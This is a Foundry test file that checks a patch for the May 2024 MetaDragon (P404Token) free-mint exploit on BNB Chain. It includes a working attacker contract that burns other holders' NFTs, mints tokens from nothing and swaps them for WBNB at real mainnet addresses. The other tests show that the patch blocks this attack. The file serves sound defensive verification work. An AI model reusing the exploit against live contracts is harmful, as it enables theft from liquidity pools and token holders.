// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the MetaDragon (P404) free mint, May 2024.
//
// The fix (patch/fix.diff): P404Token._erc721ToErc20() reads the NFT's owner and requires it
// to be the caller, or the token contract itself (which holds the NFT only transiently, after
// the authorized transferFrom/safeTransferFrom redemption path moved it there). The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/token.sol) compiled
// with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-05-MetaDragon_exp -vv

interface IMeta {
    function transfer(address to, uint256 value) external returns (bool);
    function approve(address spender, uint256 value) external returns (bool);
    function balanceOf(address who) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function ownerOf(uint256 tokenId) external view returns (address);
    function safeTransferFrom(address from, address to, uint256 tokenId) external;
}

interface IERC20Min {
    function balanceOf(address who) external view returns (uint256);
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

IMeta constant META = IMeta(0xEF1f39d8391cdDcaee62b8b383cB992F46a6ce4f);
address constant META_NFT = 0x336a7675a863C12F7B49061B3ecb9E54bE5e2120;
address constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant PAIR = 0x0a86a9Cc823f8FEbc1D26f1f880bE3C986e7C042;

uint256 constant END_TOKEN_ID = 40;
uint256 constant MINT_PER_NFT = 9_800e18; // TRANSFORM_PRICE * 98%

/// The DeFiHackLabs attack from test/MetaDragon_exp.sol, moved into its own contract so it can
/// run against both versions (same calls as the Playground's synthetic exploit).
contract MetaDragonAttacker {
    function run() external {
        for (uint256 i = 0; i < END_TOKEN_ID; i++) {
            bytes memory calldatas = abi.encodeWithSignature("transfer(address,uint256)", address(META), i);
            // don't check return value
            address(META).call(calldatas);
        }
        META.approve(ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(META);
        path[1] = WBNB;
        IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            META.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }
}

contract MetaDragonPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xef1f39d8391cddcaee62b8b383cb992f46a6ce4f.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 39_141_426);
        vm.label(address(META), "P404Token");
        vm.label(META_NFT, "P404NFT");
        vm.label(PAIR, "MetaToken/WBNB pair");
    }

    function _applyPatch() internal {
        vm.etch(address(META), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (MetaDragonAttacker) {
        return new MetaDragonAttacker{salt: bytes32(uint256(0x404))}();
    }

    /// Owners of NFT ids 0..39 (address(0) for ids that no longer exist).
    function _owners() internal view returns (address[] memory owners, uint256 live) {
        owners = new address[](END_TOKEN_ID);
        for (uint256 i = 0; i < END_TOKEN_ID; i++) {
            try META.ownerOf(i) returns (address o) {
                owners[i] = o;
                live++;
            } catch {}
        }
    }

    function _firstLiveId() internal view returns (uint256 id, address holder) {
        (address[] memory owners,) = _owners();
        for (uint256 i = 0; i < END_TOKEN_ID; i++) {
            if (owners[i] != address(0) && owners[i].code.length == 0) return (i, owners[i]);
        }
        revert("no live EOA-held NFT in 0..39");
    }

    /// Control: on the original code the attacker burns 37 holders' NFTs, mints 362,600
    /// MetaToken from nothing and sells them for 7.4727 WBNB.
    function test_vulnerable_freeMintDrainsPool() public {
        (, uint256 liveBefore) = _owners();
        uint256 pairWbnbBefore = IERC20Min(WBNB).balanceOf(PAIR);
        MetaDragonAttacker attacker = _deployAttacker();
        attacker.run();
        (, uint256 liveAfter) = _owners();
        uint256 profit = IERC20Min(WBNB).balanceOf(address(attacker));
        emit log_named_uint("vulnerable: NFTs burned", liveBefore - liveAfter);
        emit log_named_decimal_uint("vulnerable: attacker WBNB", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB lost", pairWbnbBefore - IERC20Min(WBNB).balanceOf(PAIR), 18);
        assertEq(liveBefore - liveAfter, 37, "37 holders' NFTs burned");
        assertEq(profit, 7_472_668_510_259_903_860, "free mint dumped for 7.4727 WBNB");
    }

    /// The patched contract: the same attack mints nothing, burns no NFT and the pool keeps its WBNB.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (address[] memory ownersBefore, uint256 liveBefore) = _owners();
        uint256 supplyBefore = META.totalSupply();
        uint256 pairWbnbBefore = IERC20Min(WBNB).balanceOf(PAIR);
        MetaDragonAttacker attacker = _deployAttacker();

        // Each transfer(metaToken, id) now reverts inside the loop (ignored by the attacker);
        // the final swap of 0 MetaToken reaches transferFrom(attacker, pair, 0), which P404Token
        // treats as moving NFT #0 and refuses ("P404: not authorized"); the router bubbles that up
        // as TRANSFER_FROM_FAILED.
        vm.expectRevert(bytes("TransferHelper: TRANSFER_FROM_FAILED"));
        attacker.run();

        (address[] memory ownersAfter, uint256 liveAfter) = _owners();
        assertEq(liveAfter, liveBefore, "no NFT burned");
        for (uint256 i = 0; i < END_TOKEN_ID; i++) {
            assertEq(ownersAfter[i], ownersBefore[i], "NFT ownership unchanged");
        }
        assertEq(META.totalSupply(), supplyBefore, "no MetaToken minted");
        assertEq(META.balanceOf(address(attacker)), 0, "attacker holds no MetaToken");
        assertEq(IERC20Min(WBNB).balanceOf(address(attacker)), 0, "attacker gets no WBNB");
        assertEq(IERC20Min(WBNB).balanceOf(PAIR), pairWbnbBefore, "pool keeps its WBNB");
        emit log_named_uint("patched: live NFTs in 0..39 (unchanged)", liveAfter);
        emit log_named_decimal_uint("patched: pair WBNB (unchanged)", IERC20Min(WBNB).balanceOf(PAIR), 18);
    }

    /// The fix's own revert: redeeming someone else's NFT fails with "P404: not owner".
    function test_patched_nonOwnerRedeemReverts() public {
        _applyPatch();
        (uint256 id, address holder) = _firstLiveId();
        address stranger = makeAddr("stranger");
        vm.prank(stranger);
        vm.expectRevert(bytes("P404: not owner"));
        META.transfer(address(META), id);
        assertEq(META.ownerOf(id), holder, "holder keeps the NFT");
        assertEq(META.balanceOf(stranger), 0, "nothing minted");
    }

    /// Honest redemption through transfer(metaToken, id): the owner burns their NFT for 9,800 MetaToken.
    function test_patched_ownerRedeemsViaTransfer() public {
        _applyPatch();
        (uint256 id, address holder) = _firstLiveId();
        uint256 balBefore = META.balanceOf(holder);
        vm.prank(holder);
        META.transfer(address(META), id);
        assertEq(META.balanceOf(holder), balBefore + MINT_PER_NFT, "owner receives 9,800 MetaToken");
        vm.expectRevert();
        META.ownerOf(id); // burned
    }

    /// Honest redemption through safeTransferFrom(owner, metaToken, id): the NFT passes through the
    /// token contract (ownerOf == address(this) when the check runs) and the owner is paid.
    function test_patched_ownerRedeemsViaSafeTransferFrom() public {
        _applyPatch();
        (uint256 id, address holder) = _firstLiveId();
        uint256 balBefore = META.balanceOf(holder);
        vm.prank(holder);
        META.safeTransferFrom(holder, address(META), id);
        assertEq(META.balanceOf(holder), balBefore + MINT_PER_NFT, "owner receives 9,800 MetaToken");
        vm.expectRevert();
        META.ownerOf(id); // burned
    }
}
